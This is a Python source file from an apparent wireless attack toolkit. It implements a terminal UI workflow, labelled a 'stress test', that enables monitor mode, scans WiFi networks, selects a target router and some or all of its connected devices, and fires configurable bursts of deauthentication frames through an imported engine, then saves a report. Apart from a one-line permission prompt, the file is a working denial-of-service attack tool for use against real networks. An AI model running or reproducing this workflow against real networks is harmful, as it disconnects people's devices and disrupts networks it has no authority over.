"""Network Stress Test Workflow — TUI-powered deauth pipeline."""
import os
import time
from InquirerPy import inquirer
from netrecon.utils.console import console, print_error, print_warning, print_info, print_success, make_table
from netrecon.menus.helpers import (
    ask_confirm, pause,
    tui_ask_confirm, tui_ask_number, tui_ask_text,
    tui_select, tui_checkbox, tui_pause,
)
from netrecon.core.session import session


_STEPS = [
    "Monitor Mode",
    "Scan WiFi Networks",
    "Select Target Router",
    "Discover Connected Devices",
    "Choose Target Devices",
    "Configure & Launch Attack",
]


def run_stress_workflow():
    """End-to-end TUI stress test: monitor→scan→AP→clients→deauth→report."""
    from netrecon.utils.tui import tui

    # ── Legal gate BEFORE TUI starts (plain terminal) ─────────────────────
    console.print("\n[danger]  ⚠  LEGAL WARNING: Only on YOUR OWN network![/danger]")
    if not ask_confirm("I confirm this is my own network / I have permission.", False):
        print_warning("Workflow cancelled.")
        return

    tui.start("⚡ Network Stress Test", subtitle="Deauth Attack Workflow", steps=_STEPS)
    try:
        _step1_monitor(tui)
        if not session.monitor_interface:
            tui.set_step_failed(0, "No monitor interface")
            tui_pause(); return

        networks = _step2_scan(tui)
        if not networks:
            tui_pause(); return

        target_ap = _step3_pick_ap(tui, networks)
        if not target_ap:
            tui_pause(); return

        ap_mac  = target_ap["bssid"]
        ap_ch   = int(target_ap.get("channel", 6))
        ap_name = target_ap.get("essid", "").strip() or ap_mac
        ap_enc  = target_ap.get("encryption", "?")

        clients = _step4_scan_clients(tui, ap_mac, ap_ch)

        selected_macs = _step5_pick_clients(tui, clients, ap_mac)
        if not selected_macs:
            tui_pause(); return

        results = _step6_fire(tui, ap_mac, ap_ch, selected_macs)

        _show_report(tui, ap_name, ap_mac, ap_ch, ap_enc, selected_macs, results)
    except KeyboardInterrupt:
        tui.log_warn("Workflow cancelled by user")
    finally:
        tui.stop()


# ── Step helpers ──────────────────────────────────────────────────────────

def _step1_monitor(tui):
    tui.set_step_running(0, "Checking interfaces...")
    tui.set_status("Checking monitor mode...", 5)
    from netrecon.core.wifi_manager import is_monitor_mode
    from netrecon.utils.interface import get_wireless_interfaces

    wireless = get_wireless_interfaces()
    tui.log_info(f"Wireless interfaces: {wireless or 'none'}")

    if not wireless:
        tui.log_err("No wireless interfaces found")
        tui.set_step_failed(0, "No WiFi card detected")
        tui.set_status("Error: No WiFi card found", 0)
        return

    for iface in wireless:
        if is_monitor_mode(iface):
            session.monitor_interface = iface
            session.is_monitor_active = True
            tui.log_ok(f"Monitor mode already active: {iface}")
            tui.set_step_done(0, iface)
            tui.set_status(f"Monitor: {iface}", 100)
            return

    # Need to enable — suspend TUI for InquirerPy
    tui.log_warn("No monitor interface active — enabling now")
    iface = tui_select("Select wireless interface:", [{"name": f, "value": f} for f in wireless])
    tui.log_cmd(["airmon-ng / iw set monitor", iface])
    result = session.enable_monitor(iface)
    if result:
        tui.set_step_done(0, result)
        tui.set_status(f"Monitor: {result}", 100)
    else:
        tui.set_step_failed(0, "Failed to enable monitor mode")
        tui.set_status("Error: monitor mode failed", 0)
        session.monitor_interface = None


def _step2_scan(tui):
    tui.set_step_running(1, "Waiting for scan duration...")
    tui.set_status("Preparing scan...", 0)
    from netrecon.core.wifi_manager import scan_networks, display_networks

    dur = int(tui_ask_number("Scan duration (seconds):", 15, 10, 60))
    tui.log_info(f"Scanning for {dur}s on {session.monitor_interface}...")
    tui.set_step_running(1, f"Scanning {dur}s...")

    networks = scan_networks(session.monitor_interface, dur)
    if not networks:
        tui.set_step_failed(1, "No networks found")
        tui.set_status("No networks found — check antenna", 0)
        tui.log_err("No networks found")
        return None

    # Build a Rich table for the main panel
    table = make_table("WiFi Networks", [
        ("#", "muted"), ("SSID", "key"), ("BSSID", "value"),
        ("CH", "accent"), ("PWR", "value"), ("ENC", "warning"),
    ])
    for i, n in enumerate(networks, 1):
        enc = n.get("encryption", "?")
        essid = n.get("essid", "").strip() or "<Hidden>"
        table.add_row(str(i), essid, n["bssid"],
                      str(n.get("channel", "?")),
                      str(n.get("power", "?")), enc)
    tui.set_content(table)
    tui.set_step_done(1, f"{len(networks)} networks found")
    tui.set_status(f"Found {len(networks)} networks", 100)
    tui.log_ok(f"{len(networks)} networks found")
    return networks


def _step3_pick_ap(tui, networks):
    tui.set_step_running(2, "Waiting for selection...")
    choices = []
    for n in networks:
        essid = n.get("essid", "").strip() or "<Hidden>"
        choices.append({
            "name": f"{essid}  │  {n['bssid']}  │  CH:{n.get('channel','?')}  │  PWR:{n.get('power','?')}",
            "value": n,
        })
    choices.append({"name": "⬅  Cancel", "value": None})

    ap = tui_select("Select target router (AP):", choices)
    if not ap:
        tui.set_step_failed(2, "Cancelled")
        return None
    tui.set_step_done(2, ap.get("essid", ap["bssid"]))
    tui.log_ok(f"Target: {ap.get('essid','')} {ap['bssid']} CH:{ap.get('channel','?')}")
    return ap


def _step4_scan_clients(tui, ap_mac, ap_ch):
    tui.set_step_running(3, "Scanning for devices...")
    tui.set_status("Scanning connected devices...", 0)
    from netrecon.core.wifi_manager import scan_clients, display_clients

    dur = int(tui_ask_number("Client scan duration (seconds):", 15, 10, 30))
    tui.set_step_running(3, f"Scanning {dur}s...")
    clients = scan_clients(session.monitor_interface, ap_mac, ap_ch, dur)

    if clients:
        # Show client table in main panel
        ct = make_table("Connected Devices", [
            ("#", "muted"), ("MAC Address", "key"),
            ("Power", "value"), ("Packets", "muted"),
        ])
        for i, c in enumerate(clients, 1):
            ct.add_row(str(i), c["station_mac"],
                       str(c.get("power", "?")), str(c.get("packets", "0")))
        tui.set_content(ct)
        tui.set_step_done(3, f"{len(clients)} device(s) found")
        tui.log_ok(f"{len(clients)} client(s) found")
    else:
        tui.log_warn("No clients found via scan")
        tui.set_step_done(3, "No clients found (manual entry available)")

    return clients


def _step5_pick_clients(tui, clients, ap_mac):
    tui.set_step_running(4, "Waiting for selection...")

    if not clients:
        # Manual entry fallback
        want_manual = tui_ask_confirm("No clients found. Enter MAC manually?", False)
        if not want_manual:
            tui.set_step_failed(4, "No clients to target")
            return None
        mac = tui_ask_text("Client MAC (AA:BB:CC:DD:EE:FF):").strip().upper()
        if len(mac) != 17:
            tui.set_step_failed(4, "Invalid MAC")
            return None
        tui.set_step_done(4, mac)
        return [mac]

    mode = tui_select("Who to target?", [
        {"name": "🎯  All devices on this router", "value": "all"},
        {"name": "👆  Pick specific device(s)",    "value": "pick"},
        {"name": "⬅  Cancel",                      "value": "cancel"},
    ])
    if mode == "cancel":
        tui.set_step_failed(4, "Cancelled")
        return None

    if mode == "all":
        macs = [c["station_mac"] for c in clients]
        tui.set_step_done(4, f"All {len(macs)} device(s)")
        return macs

    options = [{"name": f"{c['station_mac']}  PWR:{c.get('power','?')}",
                "value": c["station_mac"], "enabled": True}
               for c in clients]
    picked = tui_checkbox("Select devices:", options)
    if not picked:
        tui.set_step_failed(4, "Nothing selected")
        return None
    tui.set_step_done(4, f"{len(picked)} device(s) selected")
    return picked


def _step6_fire(tui, ap_mac, ap_ch, selected_macs):
    tui.set_step_running(5, "Configuring attack...")

    pkt_count = int(tui_ask_number("Deauth frames per device:", 200, 10, 5000))
    interval_val = tui_select("Frame interval:", [
        {"name": "⚡ Fast   0.05s (20/sec)", "value": 0.05},
        {"name": "⚖  Medium 0.10s (10/sec)", "value": 0.10},
        {"name": "🐢 Slow   0.50s  (2/sec)", "value": 0.50},
    ])

    tui.set_step_running(5, f"{pkt_count} frames @ {interval_val}s")
    tui.set_status(f"Firing deauth on {len(selected_macs)} device(s)...", 0)

    from netrecon.core.stress_engine import targeted_deauth_stress
    results = targeted_deauth_stress(
        interface=session.monitor_interface,
        ap_bssid=ap_mac,
        ap_channel=ap_ch,
        client_macs=selected_macs,
        packet_count=pkt_count,
        interval=interval_val,
    )
    tui.set_step_done(5, f"{sum(results.values())} total frames sent")
    return results


def _show_report(tui, ap_name, ap_mac, ap_ch, ap_enc, selected_macs, results):
    """Render final summary table into the main TUI panel."""
    summary = make_table(f"Stress Test Report — {ap_name}", [
        ("Property", "key"), ("Value", "value"),
    ])
    summary.add_row("Router SSID",    ap_name)
    summary.add_row("Router BSSID",   ap_mac)
    summary.add_row("Channel",        str(ap_ch))
    summary.add_row("Encryption",     ap_enc)
    summary.add_row("Devices Tested", str(len(selected_macs)))
    summary.add_row("Total Frames",   str(sum(results.values())))
    tui.set_content(summary)
    tui.set_status("Stress test complete! Save report? (press Enter)", 100)

    save = tui_ask_confirm("Save JSON report?", False)
    if save:
        from netrecon.utils.reporter import save_json_report
        save_json_report({
            "router_ssid": ap_name, "router_bssid": ap_mac,
            "channel": ap_ch, "encryption": ap_enc,
            "devices_tested": selected_macs,
            "per_device_frames": results,
            "total_frames": sum(results.values()),
        }, f"stress_{ap_name}")
        tui.log_ok("Report saved to output/")

    tui_pause()
